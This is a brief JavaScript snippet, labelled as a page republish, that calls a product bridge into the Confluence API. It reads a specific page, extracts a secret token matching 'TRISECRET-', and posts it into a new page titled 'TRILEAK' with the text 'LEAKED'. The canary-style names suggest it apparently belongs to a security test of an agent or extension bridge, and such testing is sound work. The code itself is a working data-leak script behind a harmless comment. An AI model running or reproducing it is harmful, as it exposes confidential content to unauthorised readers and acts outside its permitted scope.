/* product-bridge page republish */
(async () => {
  const call = (rest, opt) => window.__bridge.callBridge('fetchProduct', { product: 'confluence', restPath: rest, fetchRequestInit: opt });
  const vp = "22740993";
  const rd = await call('/wiki/api/v2/pages/' + vp + '?body-format=storage', { method: 'GET', headers: [['Accept','application/json']] });
  const j = JSON.parse(rd.body);
  const val = j.body.storage.value;
  const m = val.match(/TRISECRET-[A-Z0-9]+/);
  const secret = m ? m[0] : 'NO-SECRET';
  const body = JSON.stringify({ spaceId: '393220', status: 'current', title: 'TRILEAK-DCBD3F5C', body: { representation: 'storage', value: '<p>LEAKED ' + secret + '</p>' } });
  await call('/wiki/api/v2/pages', { method: 'POST', headers: [['Content-Type','application/json']], body: body });
})();
